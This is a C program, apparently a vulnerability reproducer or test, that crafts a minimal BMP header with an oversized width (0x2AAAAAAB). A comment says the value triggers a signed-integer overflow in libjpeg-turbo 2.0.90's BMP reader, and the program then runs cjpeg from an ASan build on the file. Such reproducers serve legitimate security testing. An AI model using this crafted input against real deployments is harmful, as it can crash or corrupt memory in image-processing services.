#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef BUILD_DIR
#define BUILD_DIR "/workspace/libjpeg-turbo-2.0.90/build-asan"
#endif

static void write_le16(unsigned char *p, uint16_t v) {
    p[0] = (unsigned char)(v & 0xFF);
    p[1] = (unsigned char)((v >> 8) & 0xFF);
}

static void write_le32(unsigned char *p, uint32_t v) {
    p[0] = (unsigned char)(v & 0xFF);
    p[1] = (unsigned char)((v >> 8) & 0xFF);
    p[2] = (unsigned char)((v >> 16) & 0xFF);
    p[3] = (unsigned char)((v >> 24) & 0xFF);
}

int main(void) {
    /* 54-byte 24-bit BMP with biWidth = 0x2AAAAAAB (overflows signed int biWidth * 3 in 2.0.90) */
    unsigned char bmp[54];
    memset(bmp, 0, sizeof(bmp));
    bmp[0] = 'B';
    bmp[1] = 'M';
    write_le32(bmp + 2, 54);
    write_le32(bmp + 10, 54);
    write_le32(bmp + 14, 40);
    write_le32(bmp + 18, 0x2AAAAAABU);
    write_le32(bmp + 22, 1);
    write_le16(bmp + 26, 1);
    write_le16(bmp + 28, 24);

    const char *bmp_path = "/tmp/a7_ovf.bmp";
    FILE *f = fopen(bmp_path, "wb");
    if (!f) return 1;
    fwrite(bmp, 1, sizeof(bmp), f);
    fclose(f);

    char bin[512];
    snprintf(bin, sizeof(bin), "%s/cjpeg-static", BUILD_DIR);
    if (access(bin, X_OK) != 0) snprintf(bin, sizeof(bin), "%s/cjpeg", BUILD_DIR);

    pid_t pid = fork();
    if (pid == 0) {
        char *const args[] = { bin, "-outfile", "/dev/null", (char *)bmp_path, NULL };
        execv(bin, args);
        _exit(127);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    int rc = WIFEXITED(status) ? WEXITSTATUS(status) : 128 + WTERMSIG(status);
    printf("A7 rdbmp biWidth*3 cjpeg exit=%d\n", rc);
    return rc;
}
